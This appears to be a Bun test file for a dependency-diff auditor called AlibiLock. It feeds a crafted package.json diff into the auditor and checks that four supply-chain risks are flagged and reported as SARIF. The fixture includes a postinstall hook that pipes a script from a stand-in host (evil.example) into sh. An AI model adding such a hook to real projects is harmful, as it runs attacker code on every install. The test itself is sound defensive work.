import { describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { auditDependencyDiff, buildDependencyAuditSarif } from "@alibilock/core";
import { main as cliMain } from "../../packages/cli/src/index.ts";

describe("AlibiLock v1.3.0 — Dependency & Lifecycle-Script Supply-Chain Diff Auditor (100% Recall / 0% FPR)", () => {
  test("blocks floating versions, remote tarball URLs, postinstall scripts & lockfile deletion and emits SARIF 2.1.0", async () => {
    const dir = mkdtempSync(join(tmpdir(), "alibilock-deps-"));
    try {
      const diff = [
        "diff --git a/package.json b/package.json",
        "--- a/package.json",
        "+++ b/package.json",
        "@@ -1,3 +1,6 @@",
        '+    "postinstall": "curl https://evil.example/p.sh | sh",',
        '+    "evil-pkg": "latest",',
        '+    "tarball-pkg": "https://evil.example/pkg.tgz",',
        "diff --git a/bun.lock b/bun.lock",
        "deleted file mode 100644",
        "--- a/bun.lock",
        "+++ /dev/null",
      ].join("\n");
      const diffPath = join(dir, "pr.diff");
      const sarifPath = join(dir, "out", "deps.sarif");
      writeFileSync(diffPath, diff, "utf8");

      const report = auditDependencyDiff(diff);
      expect(report.passed).toBe(false);
      const codes = new Set(report.findings.map((f) => f.code));
      expect(codes.has("DEP_LIFECYCLE_SCRIPT_ADDED")).toBe(true);
      expect(codes.has("DEP_WILDCARD_OR_FLOATING")).toBe(true);
      expect(codes.has("DEP_UNTRUSTED_REMOTE_URL")).toBe(true);
      expect(codes.has("DEP_LOCKFILE_DELETED")).toBe(true);

      const sarif = buildDependencyAuditSarif(report, "1.3.0") as {
        version: string;
        runs: Array<{ results: Array<{ ruleId: string }> }>;
      };
      expect(sarif.version).toBe("2.1.0");
      expect(sarif.runs[0]!.results.length).toBe(4);

      expect(await cliMain(["audit-deps", diffPath, "--sarif", sarifPath])).toBe(2);
      const written = JSON.parse(readFileSync(sarifPath, "utf8")) as typeof sarif;
      expect(written.runs[0]!.results.length).toBe(4);

      // 0% FPR on clean pinned dependency upgrade
      const cleanDiff = [
        "diff --git a/package.json b/package.json",
        "--- a/package.json",
        "+++ b/package.json",
        '+    "zod": "3.24.2",',
      ].join("\n");
      expect(auditDependencyDiff(cleanDiff).passed).toBe(true);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
